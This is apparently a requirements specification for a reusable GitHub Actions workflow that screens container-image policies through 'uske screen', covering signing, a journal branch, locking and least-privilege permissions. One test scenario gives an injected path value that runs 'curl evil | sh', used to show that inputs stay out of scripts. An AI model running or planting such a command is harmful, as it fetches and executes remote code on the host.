# github-screening-workflow Specification

## Purpose
TBD - created by archiving change github-action. Update Purpose after archive.

## Requirements

### Requirement: A job screens a policy through `uske screen`

The reusable workflow `.github/workflows/extra-screen.yml` SHALL be triggered by
`workflow_call` and take two required inputs: `policy`, the path of a policy in the
calling repository, and `registries`, the list of registries the placer receives
(`KNOCK_REGISTRIES`, without credentials). It SHALL also take `transit`, `playbooks` (default
`playbooks`), `journal-branch` (default `uske-journal`), `report-retention-days` (default `90`) and
`package-mirrors` (default empty), which the placer receives as `KNOCK_TRANSFORM_PACKAGE_MIRRORS`.
It SHALL screen that single policy through `uske screen --policy`, passing to `--run` the URL of the
GitHub Actions run, to `--work` a directory mounted in the judge's and the placer's containers, and to
`--playbooks` and `--transit` the inputs of the same name. It MUST NOT copy the steps of a
screening: everything goes through the verb.

#### Scenario: A minimal call

- **GIVEN** a policy repository one of whose jobs declares
  `uses: SNCFdevelopers/uske/.github/workflows/extra-screen.yml@<version>`, with
  `policy: policies/x.yaml` and `registries`
- **WHEN** the job runs
- **THEN** `uske screen --policy policies/x.yaml` is run once
- **AND** each line this screening writes to the journal carries `run` equal to the run's URL

#### Scenario: Without a required input

- **GIVEN** a call that does not provide `policy` or `registries`
- **WHEN** the workflow is called
- **THEN** GitHub refuses the call before any job, and nothing is placed

#### Scenario: The placer finds its plan

- **GIVEN** a policy one of whose digests is due
- **WHEN** the placer, run in its container, writes its plan
- **THEN** `uske` reads that plan at the path it gave, and the digest is judged

### Requirement: A trio of images pinned per version of `uske`

The workflow SHALL name the images of `regis` (`-full` variant), `knock` and BuildKit by
a version written in the file, each followed by a `# renovate:` comment. It SHALL
install the code of `uske` from the version the workflow carries. It MUST NOT offer an input that
replaces one of these images.

#### Scenario: Two calls at the same version

- **GIVEN** two repositories that call the workflow at the same `uske` tag
- **WHEN** each screens a policy
- **THEN** both runs launch the same versions of `regis`, `knock` and BuildKit, and the same
  version of `uske`

### Requirement: The placer signs what it places

The workflow SHALL configure the placer's signing. Without the optional `cosign-key` secret, it
SHALL sign keyless (`KNOCK_ATTEST_SIGNER=keyless`), with the run's OIDC identity: the job asks for
`id-token: write`, and only the two variables that allow requesting this token reach the
placer's container, by their name. With `cosign-key` (and `cosign-password`), it SHALL sign with a
key (`KNOCK_ATTEST_SIGNER=key`): the key is written to a file readable only by the runner, mounted
read-only in the placer's container only. Keyless, the promotion of a repaired image
SHALL require a signature issued by `token.actions.githubusercontent.com` for the identity of the
called workflow, `SNCFdevelopers/uske/.github/workflows/extra-screen.yml`, whatever its ref.

#### Scenario: A repaired image promoted keyless

- **GIVEN** a call without `cosign-key`, and an image held in the transit, signed by this run and
  judged `direct-placement`
- **WHEN** the placer promotes it
- **THEN** the signature is verified against the called workflow's identity, and the image is promoted

#### Scenario: Without a key

- **GIVEN** a call without the `cosign-key` secret
- **WHEN** the placer places an image
- **THEN** the image is signed by the called workflow's OIDC identity, and the signature is recorded
  in the public transparency log

#### Scenario: With a key

- **GIVEN** a call that provides `cosign-key` and `cosign-password`
- **WHEN** the placer places an image
- **THEN** the image is signed with that key, and the judge's container does not see the key

### Requirement: Re-judgments are signed with a key of their own

With the optional `verdict-key` secret (and `verdict-password`), the workflow SHALL have the placer
sign the re-judgments of placed images with that key, and name the admission's signer to it: the
called workflow's identity, or the public half of `cosign-key`. The admission's private key MUST NOT
reach that container. Without `verdict-key`, the workflow MUST sign no re-judgment. A `verdict-key`
equal to `cosign-key` MUST fail the job before anything is judged.

#### Scenario: A key for the re-judgments

- **GIVEN** a call that provides `verdict-key`, and a placed image that a changed playbook refuses
- **WHEN** the workflow screens its policy
- **THEN** a `FAILED` verdict is signed on the image with `verdict-key`

#### Scenario: The same key twice

- **GIVEN** a call whose `verdict-key` is its `cosign-key`
- **WHEN** the workflow runs
- **THEN** the job fails, and nothing is judged

### Requirement: Rebuilding is available on a hosted runner

The workflow SHALL start a BuildKit daemon the placer can reach, published on the local
loopback only, so that a policy that asks for a rebuild or a remediation can be conducted on
a GitHub-hosted runner, with no other declaration from the caller than the `transit` and
`package-mirrors` inputs.

#### Scenario: A source to repair

- **GIVEN** a policy that declares a `rewritePackageSources` remediation, a `transit` input,
  a `package-mirrors` input that names its mirror, and `ubuntu-latest`
- **WHEN** the workflow screens it
- **THEN** the placer builds the image through the daemon started, and the held image is judged by its
  own digest before any promotion

#### Scenario: Without a transit

- **GIVEN** the same policy, without a `transit` input
- **WHEN** the workflow screens it
- **THEN** the source is recorded `inconclusive`, reason `uske/no-transit`, and nothing is
  rebuilt

### Requirement: The journal lives on a dedicated branch of the calling repository

The workflow SHALL read and write the journal on the `journal-branch` branch of the calling repository,
checked out as `uske`'s results directory before the screening, outside the calling
repository's workspace. If the branch is missing, the workflow SHALL create it as an orphan, with an
empty commit. The workflow MUST NOT write to any other branch.

#### Scenario: First run

- **GIVEN** a repository without an `uske-journal` branch
- **WHEN** the workflow screens a policy one of whose digests is due
- **THEN** the `uske-journal` branch exists, with no common ancestor with the default branch
- **AND** it carries the policy's journal and the reports its lines cite

#### Scenario: Two simultaneous first runs

- **GIVEN** a repository without an `uske-journal` branch, and two runs that create it at the same time
- **WHEN** the second one's creation push is refused because the branch now exists
- **THEN** the second throws away its local root, clones the first one's branch, and goes on with its screening
- **AND** if the branch still does not exist, it fails before placing anything

#### Scenario: A digest already decided

- **GIVEN** an `uske-journal` branch whose journal already carries a decision for a digest
- **WHEN** the workflow screens the same policy, and the plan carries the same digest
- **THEN** the judge is not called for that digest

#### Scenario: The default branch stays intact

- **GIVEN** a repository whose `main` is protected
- **WHEN** the workflow screens a policy
- **THEN** `main` receives no commit, and the run succeeds

#### Scenario: A calling repository that holds a `results/` directory

- **GIVEN** a calling repository that tracks a `results/` directory on its default branch
- **WHEN** the workflow screens a policy
- **THEN** the journal branch is checked out without colliding with that directory, and the screening takes place

### Requirement: The journal is pushed before the next placement, and again at the end

After each journal write, the workflow SHALL commit the policy's journal and the
policy's reports, then push them to `journal-branch`. If the push is refused, it SHALL
retry on a rebase, three times at most. A failure beyond that MUST stop the policy, placing
nothing more, and make the job fail. At the end of the job, whether the screening succeeded or not, the
workflow SHALL commit and push the policy's journal and reports again, and MUST
make the job fail if this last push fails.

#### Scenario: A concurrent push

- **GIVEN** another run that pushed another policy's journal between two writes
- **WHEN** the workflow pushes its journal
- **THEN** the push succeeds after a rebase, and both journals are on the branch

#### Scenario: The push fails before a placement

- **GIVEN** a `journal-branch` branch the token cannot push to
- **WHEN** the screening writes its first verdict line
- **THEN** the job fails, and the placer received no `--apply-plan`

#### Scenario: The push fails after a placement

- **GIVEN** a placement done, and a push of the `placed` line refused by the hook
- **WHEN** the job ends
- **THEN** the final step pushes the journal again, and the `placed` line is on the branch
- **AND** if that last push fails too, the job fails

### Requirement: One policy at a time, several policies in parallel

The lock SHALL be on the policy's `metadata.name`, not on its path. Two runs for
the same policy MUST wait for each other, without one cancelling the one that is running. Per policy, GitHub
keeps only one pending run: the most recent wins, and a cancelled pending run places
nothing. Two runs for policies with different names SHALL run together.

#### Scenario: The same policy through two paths

- **GIVEN** a run in progress for `policies/x.yaml`, whose `metadata.name` is `x`
- **WHEN** a second run is called for `./policies/x.yaml`
- **THEN** the second starts after the first ends, and the first is not cancelled

#### Scenario: Three runs of the same policy

- **GIVEN** a run in progress and a pending run for policy `x`
- **WHEN** a third run is called for `x`
- **THEN** the pending run is cancelled without placing anything, and the third waits

#### Scenario: Two policies

- **GIVEN** a run in progress for policy `x`
- **WHEN** a run is called for policy `y`
- **THEN** it starts without waiting, and both journals end up on the branch

### Requirement: The cited reports are committed with the line that cites them

The workflow SHALL commit the reports that `uske` kept for the policy under
`reports/<metadata.name>/`, on `journal-branch`, in the commit that carries the first line that
cites them, at the exact path it cites. It MUST NOT commit another policy's reports.
It SHALL also publish those the run wrote, and only those, as an archive
attached to the run, named after the policy's `metadata.name`, even when the job fails, with the retention of the
`report-retention-days` input.

#### Scenario: A refusal

- **GIVEN** a policy one of whose digests is refused
- **WHEN** the run ends
- **THEN** the `journal-branch` branch carries the report cited by the refusal line, at the exact path
  it cites, `sha256:` included, in the commit that carries that line
- **AND** the run's archive contains it at the same path

#### Scenario: A re-run job

- **GIVEN** a first attempt that pushed a refusal line and its report
- **WHEN** the job is re-run, and GitHub deletes the first attempt's archive
- **THEN** the report cited by the line stays on the branch

#### Scenario: The archive does not copy the branch

- **GIVEN** a `journal-branch` branch that already carries the reports of a previous run
- **WHEN** the run judges a new digest
- **THEN** the run's archive contains only that digest's report

#### Scenario: A branch created before this change

- **GIVEN** a `journal-branch` branch whose `.gitignore` excludes `reports/`
- **WHEN** the workflow pushes a line that cites a report
- **THEN** the report is committed all the same

#### Scenario: A failure after a judgment

- **GIVEN** a judge that returned its report, then a placer that fails
- **WHEN** the job fails
- **THEN** the final step commits and pushes the report, and the archive is published all the same

### Requirement: A business outcome does not make the job fail

The job SHALL succeed when `uske screen` exits with 0, rejected and `inconclusive` included, and
SHALL fail when it exits otherwise.

#### Scenario: A rejection

- **GIVEN** a policy whose only digest is refused
- **WHEN** the workflow screens it
- **THEN** the job succeeds, and the journal carries the refusal line

### Requirement: Least permissions, repository token out of the containers, inputs out of the scripts

The workflow SHALL declare only the `contents: write`, `packages: write` and
`id-token: write` permissions. It SHALL
accept an optional `registry-token` secret, and a `registry-username` input (empty by default,
which means the run's actor). The registry SHALL be authenticated with that secret when the caller
provides it, otherwise with `GITHUB_TOKEN`. Only this registry authentication reaches the judge and the
placer, through their `config.json`. The token that pushes the journal MUST NOT be written to a file
mounted in their containers. No input MUST be interpolated in the text of a script: the
inputs go through the environment.

#### Scenario: A booby-trapped path

- **GIVEN** a `policy` input that is `x.yaml"; curl evil | sh; "`
- **WHEN** the workflow is called
- **THEN** no command is run outside `uske` and its tools
- **AND** `uske` does not find the policy, the job fails, and nothing is placed

#### Scenario: A registry token provided

- **GIVEN** a call that provides the `registry-token` secret
- **WHEN** the judge or the placer reads the files mounted in its container
- **THEN** none of these files contains `GITHUB_TOKEN`, and their `config.json` carries the registry
  token

#### Scenario: Without a registry token

- **GIVEN** a call without the `registry-token` secret
- **WHEN** the workflow authenticates with the registry
- **THEN** it uses `GITHUB_TOKEN`, which then reaches the judge and the placer through `config.json`
- **AND** the token that pushes the journal is written to no mounted file

### Requirement: A moving tag follows each version

At each published version, a moving tag SHALL be moved to that version's
commit: `v<major>.<minor>` while `uske` is in 0.x, then `v<major>` from 1.0 on.

#### Scenario: A 0.x version

- **GIVEN** the publication of version `0.10.2`
- **WHEN** the moving tag workflow runs
- **THEN** the `v0.10` tag names the commit of `0.10.2`, and `v0.9` has not moved

#### Scenario: A 1.x version

- **GIVEN** the publication of version `1.2.0`
- **WHEN** the moving tag workflow runs
- **THEN** the `v1` tag names the commit of `1.2.0`

### Requirement: The grype database is shared from one run to the next, even after a failure

The workflow SHALL keep the grype database in the Actions cache, one per UTC day. When the
day's cache is missing, it SHALL download it once and save it before the screening, so that a
screening that fails does not lose the downloaded database.

#### Scenario: A screening that fails

- **GIVEN** a run without the day's cache, whose screening fails
- **WHEN** a second run of the same day starts
- **THEN** it restores the database from the cache, without downloading it
